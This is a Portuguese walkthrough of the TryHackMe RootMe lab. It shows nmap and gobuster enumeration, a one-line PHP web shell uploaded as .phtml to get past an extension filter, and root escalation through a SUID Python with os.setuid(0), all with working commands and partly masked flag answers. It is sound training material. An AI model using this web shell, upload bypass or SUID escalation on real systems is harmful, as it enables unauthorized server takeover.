# RootMe

Sala: [RootMe](https://tryhackme.com/room/rrootme) · Categoria: Challenge

## Tarefa 1, pergunta 1 - Iniciar a sala

Inicie a Lab Machine e confirme que a Kali local alcança o alvo pela VPN. Marque a etapa inicial.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - Portas abertas

Execute `nmap -sC -sV -Pn IP` e conte as portas em estado `open`. Não conte portas filtradas.

Resposta: `...`

## Tarefa 2, pergunta 2 - Versão do Apache

Na saída do mesmo Nmap, leia a versão do serviço HTTP Apache. Use a parte numérica da versão, sem o nome da distribuição.

Resposta: `2.4...`

## Tarefa 2, pergunta 3 - Serviço de acesso remoto

Confira no Nmap o nome do serviço na outra porta aberta, usada depois para acesso remoto. Envie somente o nome do protocolo.

Resposta: `s...`

## Tarefa 2, pergunta 4 - Confirmar a enumeração

Depois de registrar as portas e o serviço, marque a pergunta informativa da tarefa 2.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 5 - Diretório de upload

Enumere com `gobuster dir -u http://IP/ -w /usr/share/wordlists/dirb/common.txt`. Abra o diretório do painel para confirmar o formulário de envio; use o caminho mostrado pelo Gobuster como resposta.

Resposta: `/pa...`

## Tarefa 3, pergunta 1 - Flag do usuário

Crie um PHP de teste mínimo e tente enviá-lo pelo formulário do painel. Observe o bloqueio de `.php`; teste a extensão `.phtml` e, se essa instância não a executar, `.php5`. Use o nome e a extensão **efetivamente aceitos** nos comandos seguintes:

```bash
printf '%s\n' '<?php if (isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>' > probe.phtml
curl -G --data-urlencode 'cmd=id' 'http://<IP>/uploads/probe.phtml'
```

Confirme que a resposta do URL mostra `www-data`. Pelo mesmo parâmetro `cmd`, execute `find /var/www -type f -name user.txt 2>/dev/null` e depois `cat <CAMINHO_ENCONTRADO>` para ler a flag. Se mudar a extensão do upload, mude também o URL.

Resposta: `THM{y0u...}`

## Tarefa 4, pergunta 1 - Binário SUID

Enumere com `find / -type f -perm -4000 2>/dev/null` e confira os candidatos Python com `ls -l`. O caminho do interpretador pertencente a root com bit SUID é a resposta.

Resposta: `/us...`

## Tarefa 4, pergunta 2 - Confirmar o binário

Depois de identificar o interpretador SUID no laboratório, marque a etapa informativa.

Resposta: sem entrada; clique em **Check**.

## Tarefa 4, pergunta 3 - Flag de root

Use o caminho do Python SUID identificado acima para ajustar o UID efetivo e conferir `id`:

```bash
PY_SUID='<CAMINHO_DO_PYTHON_SUID>'
"$PY_SUID" -c 'import os; os.setuid(0); os.system("id")'
```

Confirme `uid=0` e use o mesmo interpretador para ler `/root/root.txt`:

```bash
"$PY_SUID" -c 'import os; os.setuid(0); print(open("/root/root.txt").read())'
```

O resultado do `id` e a leitura devem vir do mesmo binário SUID.
Encerre a Lab Machine e remova os arquivos de teste da Kali. O encerramento da VM descarta o upload no alvo.

Resposta: `THM{pr1...}`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
